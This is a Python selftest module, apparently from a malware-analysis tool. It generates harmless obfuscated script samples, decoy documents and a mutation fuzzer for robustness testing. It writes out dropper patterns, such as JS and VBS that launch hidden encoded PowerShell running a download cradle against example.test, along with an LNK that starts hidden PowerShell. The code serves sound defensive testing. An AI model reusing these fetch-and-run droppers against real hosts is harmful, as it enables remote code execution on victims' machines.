# =============================================================================
# SELFTEST (edge cases / robustness / fuzzing)  -  area "edge"
# =============================================================================
#
# A benign synthetic sample factory shared by the edge selftests and the pytest
# acceptance/edge/security suites, a small deterministic mutation fuzzer, and fast
# robustness selftests.  Everything is generated in memory: Write-Host "hello",
# WScript.Echo "hello", echo hello, MsgBox "hello", app.alert('test') and URLs under
# example.test only.  Nothing is executed natively and nothing is fetched.

_EDGE_PS_HELLO = 'Write-Host "hello"'
_EDGE_PAYLOAD_URL = "http://example.test/payload.ps1"


def _edge_b64_utf16(text: str) -> str:
    return base64.b64encode(text.encode("utf-16-le")).decode()


def _edge_ps_samples() -> dict[str, tuple[bytes, str, str]]:
    """PowerShell single-stage samples: name -> (data, filename, expected final substring)."""
    hello = _EDGE_PS_HELLO
    gz = base64.b64encode(gzip.compress(hello.encode(), mtime=0)).decode()
    chars = ",".join(str(ord(c)) for c in hello)
    return {
        "ps_enc": (f"powershell -NoProfile -EncodedCommand {_edge_b64_utf16(hello)}".encode(),
                   "enc.ps1", "write-host"),
        "ps_gzip": ((f"$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{gz}'));"
                     "IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,"
                     "[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()").encode(),
                    "gzip.ps1", "write-host"),
        "ps_chararray": (f"iex (-join [char[]]({chars}))".encode(), "chars.ps1", "write-host"),
        "ps_format": ("& ('{1}{0}' -f 'Host','Write-') \"hello\"\r\n".encode(), "fmt.ps1", "write-host"),
        "ps_concat": ("iex ('Wri'+'te-Ho'+'st \"hel'+'lo\"')".encode(), "concat.ps1", "write-host"),
        "ps_reverse": ("iex ((')\"olleh\" tsoH-etirW(' -split '' | Sort-Object {$_} -Descending) -join '')"
                       .encode(), "rev.ps1", ""),
    }


def _edge_bat_samples() -> dict[str, tuple[bytes, str, str]]:
    pool = "abcdefghijklmnopqrstuvwxyz "
    picks = "".join(f"%p:~{pool.index(c)},1%" for c in "echo hello")
    return {
        "bat_substring": (f"@echo off\r\nset p={pool}\r\n{picks}\r\n".encode(), "sub.bat", "echo hello"),
        "bat_setcall": (b"@echo off\r\nset a=ec\r\nset b=ho\r\nset c= hel\r\nset d=lo\r\ncall %a%%b%%c%%d%\r\n",
                        "set.bat", "echo hello"),
        "bat_caret": (b"@e^c^h^o of^f\r\ne^c^h^o h^e^l^l^o\r\n", "caret.cmd", "echo hello"),
    }


def _edge_vbs_samples() -> dict[str, tuple[bytes, str, str]]:
    payload = 'WScript.Echo "hello"'
    chrs = " & ".join(f"Chr({ord(c)})" for c in payload)
    rev = payload[::-1].replace('"', '""')
    out = {
        "vbs_chr": (f"Execute {chrs}\r\n".encode(), "chr.vbs", "wscript.echo"),
        "vbs_strreverse": (f'Execute StrReverse("{rev}")\r\n'.encode(), "rev.vbs", "wscript.echo"),
        "vbs_replace": ('Dim s\r\ns = Replace("WSXcript.EXcho ""hello""", "X", "")\r\nExecute s\r\n'.encode(),
                        "rep.vbs", "wscript.echo"),
    }
    enc = globals().get("_rcp_vbe_encode")
    vbe = enc(payload) if enc else None
    if vbe:
        out["vbe"] = (vbe.encode(), "enc.vbe", "wscript.echo")
    return out


def _edge_js_samples() -> dict[str, tuple[bytes, str, str]]:
    code = "WScript.Echo('hello')"
    unesc = "".join(f"%{b:02X}" for b in code.encode())
    fcc = ",".join(str(ord(c)) for c in code)
    return {
        "js_unescape": (f"eval(unescape('{unesc}'));".encode(), "un.js", "wscript.echo"),
        "js_fromcharcode": (f"eval(String.fromCharCode({fcc}));".encode(), "fcc.js", "wscript.echo"),
        "js_0x": (("var _0x4e2a=['length','split',\"WScript.Echo('hello')\",'join'];"
                  "function _0x1c3d(_0x2a91){_0x2a91=_0x2a91-0x0;return _0x4e2a[_0x2a91];}"
                  "eval(_0x1c3d(0x2));").encode(), "ox.js", "wscript.echo"),
        "js_hex": (("eval('" + "".join(f"\\x{b:02x}" for b in code.encode()) + "');").encode(),
                   "hex.js", "wscript.echo"),
    }


def _edge_multistage_samples() -> dict[str, tuple[bytes, str, str]]:
    """JS -> PS and VBS -> PS droppers down to a download cradle for example.test."""
    ps = f"IEX (New-Object Net.WebClient).DownloadString('{_EDGE_PAYLOAD_URL}'); {_EDGE_PS_HELLO}"
    enc = _edge_b64_utf16(ps)
    js = ("var sh = new ActiveXObject('WScript.Shell');\r\n"
          f"sh.Run('powershell -nop -w hidden -enc {enc}', 0, false);\r\n")
    vbs = ('Set sh = CreateObject("WScript.Shell")\r\n'
           f'sh.Run "powershell -nop -w hidden -enc {enc}", 0, False\r\n')
    return {
        "js_to_ps": (js.encode(), "dropper.js", "downloadstring"),
        "vbs_to_ps": (vbs.encode(), "dropper.vbs", "downloadstring"),
    }


def _edge_docm() -> bytes:
    macro = 'Sub AutoOpen()\r\n    MsgBox "hello"\r\nEnd Sub\r\n'
    return _doc_test_docx("<w:p><w:r><w:t>Enable Content</w:t></w:r></w:p>",
                          macro=_doc_test_vba_project(macro))


def _edge_docx_template() -> bytes:
    rel = ('<Relationship Id="rIdT" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
           'relationships/attachedTemplate" Target="http://example.test/template.dotm" TargetMode="External"/>')
    return _doc_test_docx("<w:p><w:r><w:t>Invoice</w:t></w:r></w:p>", settings_rels=rel)


def _edge_docx_qr() -> bytes:
    png = _qr_test_png()
    rel = ('<Relationship Id="rIdI" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
           'relationships/image" Target="media/image1.png"/>')
    body = ('<w:p><w:r><w:t>Scan the QR code to verify your account</w:t></w:r></w:p>'
            '<w:p><w:r><w:drawing><a:blip xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" '
            'r:embed="rIdI"/></w:drawing></w:r></w:p>')
    return _doc_test_docx(body, doc_rels=rel, extra={"word/media/image1.png": png})


def _edge_pdf_qr() -> bytes:
    fitz = _qr_fitz()
    doc = fitz.open()
    page = doc.new_page()
    page.insert_text((72, 72), "Scan the QR code to verify your account", fontsize=12)
    page.insert_image(fitz.Rect(72, 100, 272, 300), stream=_qr_test_png())
    data = doc.tobytes()
    doc.close()
    return data


def _edge_lnk() -> bytes:
    target = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    args = f"-NoProfile -WindowStyle Hidden -EncodedCommand {_edge_b64_utf16(_EDGE_PS_HELLO)}"
    return _ctr_test_lnk(target, args, idlist=target)


def _edge_zip_password(member: str = "dir/hello.ps1", data: bytes = b'Write-Host "hello"\r\n') -> bytes:
    pyzipper = optional_import("pyzipper")
    buf = io.BytesIO()
    with pyzipper.AESZipFile(buf, "w", compression=pyzipper.ZIP_DEFLATED, encryption=pyzipper.WZ_AES) as zf:
        zf.setpassword(b"infected")
        zf.writestr(member, data)
    return buf.getvalue()


def _edge_zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for k, v in members.items():
            zf.writestr(k, v)
    return buf.getvalue()


def _edge_eml() -> bytes:
    from email.message import EmailMessage  # noqa: PLC0415
    m = EmailMessage()
    m["From"] = "Sender <sender@example.test>"
    m["To"] = "victim@example.test"
    m["Subject"] = "Invoice"
    m.set_content("Please see the attached file.")
    m.add_attachment(b'WScript.Echo "hello"\r\n', maintype="application", subtype="octet-stream",
                     filename="hello.vbs")
    return m.as_bytes()


def _edge_onenote() -> bytes:
    payload = b'WScript.Echo "hello"\r\n'
    return (_DOC_ONENOTE_MAGIC + b"\x00" * 64 + "click to view hello.vbs".encode("utf-16-le") + b"\x00" * 8
            + _DOC_ONENOTE_FDSO + struct.pack("<Q", len(payload)) + b"\x00" * 12 + payload + b"\x00" * 32)


def edge_document_samples() -> dict[str, tuple[bytes, str]]:
    """Benign synthetic documents/containers: name -> (data, filename).  Skips missing builders."""
    builders: dict[str, tuple[str, Callable[[], bytes]]] = {
        "docm": ("invoice.docm", _edge_docm),
        "xlsm": ("book.xlsm", lambda: _doc_test_xlsm()),
        "docx_template": ("template.docx", _edge_docx_template),
        "rtf": ("object.rtf", lambda: _doc_test_rtf(False)),
        "pdf_openaction": ("open.pdf", lambda: _pdf_sample_openaction()),
        "pdf_qr": ("qr.pdf", _edge_pdf_qr),
        "pdf_vector_qr": ("vector.pdf", lambda: _qr_vector_pdf()),
        "docx_qr": ("qr.docx", _edge_docx_qr),
        "lnk": ("invoice.lnk", _edge_lnk),
        "zip_password": ("archive.zip", _edge_zip_password),
        "eml": ("mail.eml", _edge_eml),
        "onenote": ("note.one", _edge_onenote),
        "ole_vba": ("legacy.doc", lambda: _doc_test_vba_project('Sub AutoOpen()\r\nMsgBox "hello"\r\nEnd Sub\r\n')),
    }
    out: dict[str, tuple[bytes, str]] = {}
    for name, (fname, fn) in builders.items():
        try:
            out[name] = (fn(), fname)
        except Exception:  # noqa: BLE001 - a part (or optional lib) is absent in a partial build
            continue
    return out


def edge_script_samples() -> dict[str, tuple[bytes, str, str]]:
    """Every synthetic script sample: name -> (data, filename, expected final substring)."""
    out: dict[str, tuple[bytes, str, str]] = {}
    for fn in (_edge_ps_samples, _edge_bat_samples, _edge_vbs_samples, _edge_js_samples,
               _edge_multistage_samples):
        try:
            out.update(fn())
        except Exception:  # noqa: BLE001
            continue
    return out


# --- deterministic mutation fuzzer -----------------------------------------------------------

def edge_mutants(data: bytes, n: int = 30, seed: int = 1) -> list[tuple[str, bytes]]:
    """``n`` seeded mutants of ``data``: bit flips, truncation, chunk duplication, insertion."""
    rng = random.Random(seed)
    out: list[tuple[str, bytes]] = []
    if not data:
        return out
    for i in range(n):
        op = ("flip", "truncate", "dup", "insert", "zero")[i % 5]
        b = bytearray(data)
        if op == "flip":
            for _ in range(rng.randint(1, 16)):
                p = rng.randrange(len(b))
                b[p] ^= 1 << rng.randrange(8)
        elif op == "truncate":
            b = b[: rng.randrange(1, len(b))] if len(b) > 1 else b
        elif op == "dup":
            a = rng.randrange(len(b))
            z = min(len(b), a + rng.randint(1, 512))
            p = rng.randrange(len(b) + 1)
            b[p:p] = b[a:z] * rng.randint(1, 4)
        elif op == "insert":
            p = rng.randrange(len(b) + 1)
            b[p:p] = bytes(rng.randrange(256) for _ in range(rng.randint(1, 64)))
        else:
            a = rng.randrange(len(b))
            b[a:a + rng.randint(1, 256)] = b"\x00" * len(b[a:a + 256])
        out.append((f"{op}{i}", bytes(b)))
    return out


#: exception types that indicate a bug in our own code (not a parse failure)
EDGE_BUG_EXCEPTIONS = ("TypeError", "AttributeError", "KeyError", "IndexError", "NameError",
                       "UnboundLocalError", "ZeroDivisionError", "RecursionError", "AssertionError",
                       "ValueError: too many values", "ValueError: not enough values",
                       "UnicodeEncodeError", "OverflowError")


def edge_bug_events(ctx: AnalysisContext) -> list[str]:
    """Audit/status entries whose error looks like an exception from our own code."""
    bad: list[str] = []
    if ctx.status == "error":
        bad.append(f"status error: {ctx.error}")
    for a in ctx.audit:
        if a.get("ok") is False:
            det = str(a.get("detail", ""))
            if det.startswith(EDGE_BUG_EXCEPTIONS):
                bad.append(f"{a.get('engine')}/{a.get('action')}: {det[:300]}")
    for lyr in ctx.layers:
        if lyr.status == "error":
            bad.append(f"layer {lyr.id} error: {lyr.notes[-1:]}")
    return bad


def _edge_run(data: bytes, name: str, **opts: Any) -> AnalysisContext:
    o = {"build_yara": False}
    o.update(opts)
    ctx = run_analysis(data, name, AnalysisOptions.from_dict(o), save=False)
    ctx.cleanup()
    return ctx


def _edge_timed(fn: Callable[[], Any], timeout_s: float) -> Any:
    """Run ``fn`` in a thread; raise AssertionError when it does not finish in time."""
    box: dict[str, Any] = {}

    def go() -> None:
        try:
            box["r"] = fn()
        except BaseException as exc:  # noqa: BLE001
            box["e"] = exc

    th = threading.Thread(target=go, daemon=True)
    th.start()
    th.join(timeout_s)
    assert not th.is_alive(), f"timed out after {timeout_s}s"
    if "e" in box:
        raise box["e"]
    return box.get("r")


@selftest("edge: tiny, garbage, UTF-16LE/BE and null-byte inputs never crash", "edge")
def _st_edge_inputs() -> None:
    rng = random.Random(7)
    hello = 'Write-Host "hello"\r\n'
    cases = [b"", b"A", bytes(rng.randrange(256) for _ in range(4096)),
             b"\xff\xfe" + hello.encode("utf-16-le"), hello.encode("utf-16-le"),
             b"\xfe\xff" + hello.encode("utf-16-be"), hello.encode("utf-16-be"),
             b'Write-Host "a"\r\nWrite-Host\x00 "b"\rWrite-Host "hello"\x00\x00']
    for data in cases:
        ctx = _edge_timed(lambda d=data: _edge_run(d, "x.bin"), 60)
        assert ctx.status == "done" and not edge_bug_events(ctx), (data[:20], edge_bug_events(ctx))
    assert "Write-Host" in decode_text(hello.encode("utf-16-be"))
    assert printable_ratio(hello.encode("utf-16-be")) > 0.9


@selftest("edge: batch doubling bomb is capped (set a=%a%%a%)", "edge")
def _st_edge_bat_bomb() -> None:
    fn = service("bat_expand")
    if fn is None:
        return
    code = "@echo off\r\nset a=xx\r\n" + "".join("set a=%a%%a%\r\n" for _ in range(40)) + "echo %a%\r\n"
    out = _edge_timed(lambda: fn(code), 30)
    assert len(out) < 100_000


@selftest("edge: whitespace padding does not trigger quadratic regexes", "edge")
def _st_edge_padding() -> None:
    data = b"\t\r\n" * 200_000 + b'Write-Host "hello"\r\n'
    t0 = time.time()
    _edge_timed(lambda: triage(data, "pad.ps1") if "triage" in globals() else None, 30)
    assert time.time() - t0 < 10, time.time() - t0


@selftest("edge: network paths are recognised without touching them", "edge")
def _st_edge_unc() -> None:
    for p in ("\\\\server\\share", "//server/share", "\\\\?\\UNC\\s\\x", "smb://h/s"):
        assert is_network_path(p), p
    assert not is_network_path(str(Path(tempfile.gettempdir())))


@selftest("edge: seeded mutation fuzz subset never crashes run_analysis", "edge")
def _st_edge_fuzz() -> None:
    samples = {k: (d, f) for k, (d, f, _e) in edge_script_samples().items() if k in ("ps_enc", "vbs_chr", "js_0x")}
    docs = edge_document_samples()
    for k in ("docx_template", "rtf", "lnk", "onenote"):
        if k in docs:
            samples[k] = docs[k]
    for k, (d, f) in samples.items():
        for mname, m in edge_mutants(d, 4, seed=sum(map(ord, k))):
            ctx = _edge_timed(lambda m=m, f=f: _edge_run(m, f), 60)
            assert not edge_bug_events(ctx), (k, mname, edge_bug_events(ctx))
